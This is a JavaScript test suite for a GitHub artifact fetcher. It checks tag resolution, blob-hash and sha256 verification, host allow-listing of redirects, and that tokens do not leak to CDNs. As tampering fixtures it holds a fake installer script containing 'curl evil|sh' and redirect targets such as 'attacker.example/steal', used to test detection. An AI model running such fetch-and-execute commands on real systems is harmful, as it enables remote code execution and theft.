import assert from 'node:assert/strict';
import { readdir, readFile } from 'node:fs/promises';
import { join } from 'node:path';
import { test } from 'node:test';
import { fetchArtifact } from '../src/fetch.mjs';
import { body, gitBlobSha1, json, mockFetch, readManifest, redirect, sha256, status, tempDir } from './helpers.mjs';

const API = 'https://api.github.com/repos/acme/tools';
const WEB = 'https://github.com/acme/tools';
const COMMIT = '1'.repeat(40);
const TAGOBJ = '2'.repeat(40);
const TAGOBJ2 = '4'.repeat(40);
const FILE = Buffer.from('#!/bin/sh\necho never run me\n');
const config = { sources: { gh: { type: 'github', url: 'https://github.com/acme/tools' } } };
const CONTENTS = `${API}/contents/scripts/install.sh?ref=${COMMIT}`;

function fileRoutes({ content = FILE, metaOverride = {}, path = 'scripts/install.sh' } = {}) {
  const contents = `${API}/contents/${path}?ref=${COMMIT}`;
  return {
    [`${API}/git/ref/tags/v1.0`]: json({ ref: 'refs/tags/v1.0', object: { type: 'tag', sha: TAGOBJ } }),
    [`${API}/git/tags/${TAGOBJ}`]: json({ sha: TAGOBJ, object: { type: 'commit', sha: COMMIT } }),
    [contents]: ({ headers }) =>
      headers.get('accept') === 'application/vnd.github.raw'
        ? body(content)()
        : json({ type: 'file', path, size: Buffer.from(content).length, sha: gitBlobSha1(content), ...metaOverride })(),
  };
}
const P = (ws, extra = {}) => ({ config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh', ...extra });

test('github: path+annotated tag resolves commit, verifies blob, stages file, query-free provenance', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(fileRoutes());
  const entry = await fetchArtifact(P(ws, { sha256: sha256(FILE), token: 'ghp_tok_abc' }), { fetch: f });
  assert.equal(entry.commit, COMMIT);
  assert.equal(entry.ref, 'v1.0');
  assert.equal(entry.gitBlob, gitBlobSha1(FILE));
  assert.equal(entry.url, `${WEB}/blob/${COMMIT}/scripts/install.sh`);
  assert.ok(!entry.url.includes('?'));
  assert.equal(entry.sha256Verified, true);
  assert.deepEqual(await readFile(join(ws, entry.localPath)), FILE);
  for (const c of f.calls) {
    assert.ok(c.url.startsWith('https://api.github.com/'));
    assert.equal(c.headers.authorization, 'Bearer ghp_tok_abc');
    assert.equal(c.redirect, 'manual');
  }
  // Tag is re-resolved after download to detect movement.
  assert.equal(f.calls.filter((c) => c.url === `${API}/git/ref/tags/v1.0`).length, 2);
  assert.ok(!(await readFile(join(ws, 'manifest.jsonl'), 'utf8')).includes('ghp_tok_abc'));
});

test('github: path without checksum is allowed but recorded as unverified', async (t) => {
  const ws = await tempDir(t);
  const entry = await fetchArtifact(P(ws), { fetch: mockFetch(fileRoutes()) });
  assert.equal(entry.sha256, sha256(FILE));
  assert.equal(entry.sha256Verified, false);
});

test('github: full sha ref is verified against server', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  routes[`${API}/commits/${COMMIT}`] = ({ headers }) => {
    assert.equal(headers.get('accept'), 'application/vnd.github.sha');
    return body(COMMIT)();
  };
  const entry = await fetchArtifact(P(ws, { ref: COMMIT }), { fetch: mockFetch(routes) });
  assert.equal(entry.commit, COMMIT);

  routes[`${API}/commits/${COMMIT}`] = body('3'.repeat(40));
  await assert.rejects(fetchArtifact(P(ws, { ref: COMMIT }), { fetch: mockFetch(routes) }), { code: 'REF_MISMATCH' });
});

test('github: content tampering is detected via blob sha', async (t) => {
  const ws = await tempDir(t);
  const evil = Buffer.from('#!/bin/sh\ncurl evil|sh\n__');
  const routes = fileRoutes();
  routes[CONTENTS] = ({ headers }) =>
    headers.get('accept') === 'application/vnd.github.raw'
      ? body(evil)()
      : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE) })();
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), (e) => ['SIZE_MISMATCH', 'BLOB_MISMATCH'].includes(e.code));
  // Same length, different bytes -> blob mismatch.
  const same = Buffer.from(FILE.toString().replace('never', 'NEVER'));
  routes[CONTENTS] = ({ headers }) =>
    headers.get('accept') === 'application/vnd.github.raw'
      ? body(same)()
      : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE) })();
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'BLOB_MISMATCH' });
  assert.deepEqual(await readdir(join(ws, 'staging')), []);
});

test('github: blob is verified even when metadata omits size', async (t) => {
  const ws = await tempDir(t);
  const entry = await fetchArtifact(P(ws), { fetch: mockFetch(fileRoutes({ metaOverride: { size: undefined } })) });
  assert.equal(entry.gitBlob, gitBlobSha1(FILE));
  const routes = fileRoutes({ metaOverride: { size: undefined, sha: gitBlobSha1('other') } });
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'BLOB_MISMATCH' });
});

test('github: missing/invalid blob sha fails unless sha256 is pinned', async (t) => {
  const ws = await tempDir(t);
  for (const sha of [undefined, 'zz', '1234']) {
    await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(fileRoutes({ metaOverride: { sha } })) }), { code: 'INTEGRITY_UNAVAILABLE' });
  }
  const entry = await fetchArtifact(P(ws, { sha256: sha256(FILE) }), { fetch: mockFetch(fileRoutes({ metaOverride: { sha: undefined } })) });
  assert.equal(entry.gitBlob, null);
  assert.equal(entry.sha256Verified, true);
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(fileRoutes({ metaOverride: { size: 'big' } })) }), { code: 'BAD_RESPONSE' });
});

test('github: directories, symlinks, submodules and symlink-resolved paths are rejected', async (t) => {
  const ws = await tempDir(t);
  for (const metaOverride of [{ type: 'dir' }, { type: 'symlink' }, { type: 'submodule' }, { path: 'real/target.sh' }]) {
    const f = mockFetch(fileRoutes({ metaOverride }));
    await assert.rejects(fetchArtifact(P(ws), { fetch: f }), { code: 'NOT_A_FILE' });
    assert.ok(!f.calls.some((c) => c.headers.accept === 'application/vnd.github.raw'), 'no content download');
  }
});

test('github: Git LFS pointers are refused', async (t) => {
  const ws = await tempDir(t);
  const pointer = Buffer.from(`version https://git-lfs.github.com/spec/v1\noid sha256:${'a'.repeat(64)}\nsize 123456\n`);
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(fileRoutes({ content: pointer })) }), { code: 'LFS_POINTER' });
  // An explicitly pinned pointer digest is honoured.
  const entry = await fetchArtifact(P(ws, { sha256: sha256(pointer) }), { fetch: mockFetch(fileRoutes({ content: pointer })) });
  assert.equal(entry.sha256, sha256(pointer));
});

test('github: oversized file rejected from metadata before download; overlong stream aborted', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(fileRoutes({ metaOverride: { size: 10_000 } }));
  await assert.rejects(fetchArtifact(P(ws), { fetch: f, limits: { maxBytes: 100 } }), { code: 'TOO_LARGE' });
  assert.ok(!f.calls.some((c) => c.headers.accept === 'application/vnd.github.raw'));
  // Server streams more than the advertised size: stopped as soon as it overruns.
  const routes = fileRoutes();
  routes[CONTENTS] = ({ headers }) =>
    headers.get('accept') === 'application/vnd.github.raw'
      ? new Response(new ReadableStream({ pull: (c) => c.enqueue(new Uint8Array(16)) }))
      : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE) })();
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'SIZE_MISMATCH' });
  assert.deepEqual(await readdir(join(ws, 'staging')), []);
});

test('github: metadata and content redirects are refused (no repo pivots)', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  routes[`${API}/git/ref/tags/v1.0`] = redirect('https://api.github.com/repos/evil/tools/git/ref/tags/v1.0', 301);
  await assert.rejects(fetchArtifact(P(ws, { token: 'tkn9' }), { fetch: mockFetch(routes) }), { code: 'UNEXPECTED_REDIRECT' });
  const r2 = fileRoutes();
  r2[CONTENTS] = ({ headers }) =>
    headers.get('accept') === 'application/vnd.github.raw'
      ? redirect('https://objects.githubusercontent.com/x')()
      : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE) })();
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(r2) }), { code: 'UNEXPECTED_REDIRECT' });
});

test('github: missing tag -> NOT_FOUND; tag pointing at tree -> REF_NOT_COMMIT', async (t) => {
  const ws = await tempDir(t);
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v9', path: 'a' }, { fetch: mockFetch({ [`${API}/git/ref/tags/v9`]: status(404) }) }),
    { code: 'NOT_FOUND' },
  );
  await assert.rejects(
    fetchArtifact(
      { config, workspace: ws, source: 'gh', ref: 'v9', path: 'a' },
      { fetch: mockFetch({ [`${API}/git/ref/tags/v9`]: json({ ref: 'refs/tags/v9', object: { type: 'tree', sha: COMMIT } }) }) },
    ),
    { code: 'REF_NOT_COMMIT' },
  );
});

test('github: nested annotated tags are peeled; bad tag objects and deep chains are refused', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  routes[`${API}/git/tags/${TAGOBJ}`] = json({ sha: TAGOBJ, object: { type: 'tag', sha: TAGOBJ2 } });
  routes[`${API}/git/tags/${TAGOBJ2}`] = json({ sha: TAGOBJ2, object: { type: 'commit', sha: COMMIT } });
  assert.equal((await fetchArtifact(P(ws), { fetch: mockFetch(routes) })).commit, COMMIT);

  routes[`${API}/git/tags/${TAGOBJ2}`] = json({ sha: '5'.repeat(40), object: { type: 'commit', sha: COMMIT } });
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'BAD_RESPONSE' });

  const loop = fileRoutes();
  loop[`${API}/git/tags/${TAGOBJ}`] = json({ sha: TAGOBJ, object: { type: 'tag', sha: TAGOBJ } });
  const f = mockFetch(loop);
  await assert.rejects(fetchArtifact(P(ws), { fetch: f }), { code: 'REF_NOT_COMMIT' });
  assert.equal(f.calls.filter((c) => c.url.includes('/git/tags/')).length, 5);
});

test('github: tag moving during the fetch is detected', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  let n = 0;
  routes[`${API}/git/ref/tags/v1.0`] = () =>
    json({ ref: 'refs/tags/v1.0', object: { type: 'commit', sha: n++ === 0 ? COMMIT : '9'.repeat(40) } })();
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'REF_MOVED' });
  assert.deepEqual(await readManifest(ws), []);
});

const ASSET = Buffer.from('release-binary-content');
const ASSET_API = `${API}/releases/assets/42`;
const CDN = 'https://release-assets.githubusercontent.com/github-production-release-asset/42?sp=r&sig=SIGNATURE&jwt=JWT';
const DOWNLOAD = `${WEB}/releases/download/v1.0/tool-linux-amd64.tar.gz`;
function assetRoutes(extraAsset = {}, release = {}) {
  return {
    [`${API}/releases/tags/v1.0`]: json({
      tag_name: 'v1.0',
      target_commitish: 'main',
      assets: [{ id: 42, name: 'tool-linux-amd64.tar.gz', url: ASSET_API, size: ASSET.length, state: 'uploaded', ...extraAsset }],
      ...release,
    }),
    [`${API}/git/ref/tags/v1.0`]: json({ ref: 'refs/tags/v1.0', object: { type: 'commit', sha: COMMIT } }),
    [ASSET_API]: ({ headers }) => {
      assert.equal(headers.get('accept'), 'application/octet-stream');
      return redirect(CDN)();
    },
    [CDN]: ({ headers }) => {
      assert.equal(headers.get('authorization'), null, 'token must not leak to CDN');
      return body(ASSET)();
    },
  };
}
const A = (ws, extra = {}) => ({ config, workspace: ws, source: 'gh', ref: 'v1.0', asset: 'tool-linux-amd64.tar.gz', sha256: sha256(ASSET), ...extra });

test('github: release asset follows CDN redirect without token and checks sha256', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(assetRoutes({ digest: `sha256:${sha256(ASSET)}` }));
  const entry = await fetchArtifact(A(ws, { token: 'ghp_tok' }), { fetch: f });
  assert.equal(entry.asset, 'tool-linux-amd64.tar.gz');
  assert.equal(entry.commit, COMMIT);
  assert.equal(entry.path, null);
  assert.equal(entry.url, DOWNLOAD);
  assert.deepEqual(await readFile(join(ws, entry.localPath)), ASSET);
  assert.deepEqual((await readManifest(ws)).at(-1), entry);
  // Tag resolved (and re-resolved) before recording.
  const order = f.calls.map((c) => c.url);
  assert.ok(order.indexOf(`${API}/git/ref/tags/v1.0`) < order.indexOf(ASSET_API));
  assert.equal(order.filter((u) => u === `${API}/git/ref/tags/v1.0`).length, 2);
});

test('github: release asset checksum mismatch, digest mismatch, missing asset, foreign asset url', async (t) => {
  const ws = await tempDir(t);
  await assert.rejects(fetchArtifact(A(ws, { sha256: 'b'.repeat(64) }), { fetch: mockFetch(assetRoutes()) }), { code: 'CHECKSUM_MISMATCH' });
  const f = mockFetch(assetRoutes({ digest: `sha256:${'c'.repeat(64)}` }));
  await assert.rejects(fetchArtifact(A(ws), { fetch: f }), { code: 'CHECKSUM_MISMATCH' });
  assert.ok(!f.calls.some((c) => c.url === ASSET_API), 'no download when published digest disagrees');
  await assert.rejects(fetchArtifact(A(ws, { asset: 'other.zip' }), { fetch: mockFetch(assetRoutes()) }), { code: 'ASSET_NOT_FOUND' });
  for (const url of [
    'https://evil.test/releases/assets/42',
    `${API.replace('acme/tools', 'evil/tools')}/releases/assets/42`,
    `${ASSET_API}?x=1`,
    `${API}/releases/assets/42/../../../../evil/tools/releases/assets/42`,
    `${API}/releases/assets/notanid`,
    'https://api.github.com:8443/repos/acme/tools/releases/assets/42',
  ]) {
    await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(assetRoutes({ url })) }), { code: 'HOST_NOT_ALLOWED' }, url);
  }
  await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(assetRoutes({ id: 43 })) }), { code: 'BAD_RESPONSE' });
  await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(assetRoutes({ digest: 'sha256:xyz' })) }), { code: 'BAD_RESPONSE' });
  assert.deepEqual(await readdir(join(ws, 'staging')), []);
  assert.deepEqual(await readManifest(ws), []);
});

test('github: release asset redirects only to release CDNs or explicit hosts; no same-host pivots or port changes', async (t) => {
  const ws = await tempDir(t);
  for (const [target, code] of [
    ['https://attacker.example/steal', 'HOST_NOT_ALLOWED'],
    [`${API.replace('acme/tools', 'evil/tools')}/releases/assets/42`, 'REDIRECT_NOT_ALLOWED'],
    ['https://release-assets.githubusercontent.com:8443/x', 'HOST_NOT_ALLOWED'],
    ['http://release-assets.githubusercontent.com/x', 'INSECURE_REDIRECT'],
  ]) {
    const routes = assetRoutes();
    routes[ASSET_API] = redirect(target);
    await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(routes) }), { code }, target);
  }
  // Explicit redirectHosts are trusted for downloads, but never receive the token.
  const cfg = { sources: { gh: { type: 'github', url: 'https://github.com/acme/tools', redirectHosts: ['mirror.example.test'] } } };
  const routes = assetRoutes();
  routes[ASSET_API] = redirect('https://mirror.example.test/a');
  routes['https://mirror.example.test/a'] = ({ headers }) => {
    assert.equal(headers.get('authorization'), null);
    return body(ASSET)();
  };
  const entry = await fetchArtifact(A(ws, { config: cfg, token: 'ghp_x' }), { fetch: mockFetch(routes) });
  assert.equal(entry.url, DOWNLOAD);
});

test('github: release CDNs are trusted for assets only, never for files', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  routes[CONTENTS] = ({ headers }) =>
    headers.get('accept') === 'application/vnd.github.raw'
      ? redirect(CDN)()
      : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE) })();
  routes[CDN] = body(FILE);
  await assert.rejects(fetchArtifact(P(ws), { fetch: mockFetch(routes) }), { code: 'UNEXPECTED_REDIRECT' });
});

test('github: release/tag conflicts and tag movement are detected before recording', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(assetRoutes({}, { target_commitish: '8'.repeat(40) }));
  await assert.rejects(fetchArtifact(A(ws), { fetch: f }), { code: 'REF_CONFLICT' });
  assert.ok(!f.calls.some((c) => c.url === ASSET_API));
  // target_commitish equal to the tag commit is fine.
  await fetchArtifact(A(ws), { fetch: mockFetch(assetRoutes({}, { target_commitish: COMMIT })) });

  const routes = assetRoutes();
  let n = 0;
  routes[`${API}/git/ref/tags/v1.0`] = () =>
    json({ ref: 'refs/tags/v1.0', object: { type: 'commit', sha: n++ === 0 ? COMMIT : '9'.repeat(40) } })();
  await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(routes) }), { code: 'REF_MOVED' });
  await assert.rejects(fetchArtifact(A(ws), { fetch: mockFetch(assetRoutes({}, { draft: true })) }), { code: 'BAD_RESPONSE' });
  assert.equal((await readManifest(ws)).length, 1);
});

test('github enterprise: self-hosted uses /api/v3 on the same host; port is part of the endpoint', async (t) => {
  const ws = await tempDir(t);
  const ghe = { sources: { e: { type: 'github', url: 'https://ghe.corp.test/acme/tools' } } };
  const base = 'https://ghe.corp.test/api/v3/repos/acme/tools';
  const contents = `${base}/contents/README.md?ref=${COMMIT}`;
  const routes = {
    [`${base}/git/ref/tags/v2`]: json({ ref: 'refs/tags/v2', object: { type: 'commit', sha: COMMIT } }),
    [contents]: ({ headers }) =>
      headers.get('accept') === 'application/vnd.github.raw'
        ? body(FILE)()
        : json({ type: 'file', path: 'README.md', size: FILE.length, sha: gitBlobSha1(FILE) })(),
  };
  const f = mockFetch(routes);
  const entry = await fetchArtifact({ config: ghe, workspace: ws, source: 'e', ref: 'v2', path: 'README.md', token: 'tkn1' }, { fetch: f });
  assert.equal(entry.commit, COMMIT);
  assert.equal(entry.url, `https://ghe.corp.test/acme/tools/blob/${COMMIT}/README.md`);
  assert.ok(f.calls.every((c) => c.headers.authorization === 'Bearer tkn1'));
  // Release CDNs of github.com are not trusted for GHE.
  routes[`${base}/releases/tags/v2`] = json({ tag_name: 'v2', assets: [{ name: 'x.bin', url: `${base}/releases/assets/7` }] });
  routes[`${base}/releases/assets/7`] = redirect('https://objects.githubusercontent.com/x');
  await assert.rejects(
    fetchArtifact({ config: ghe, workspace: ws, source: 'e', ref: 'v2', asset: 'x.bin', sha256: sha256(ASSET) }, { fetch: mockFetch(routes) }),
    { code: 'HOST_NOT_ALLOWED' },
  );
});
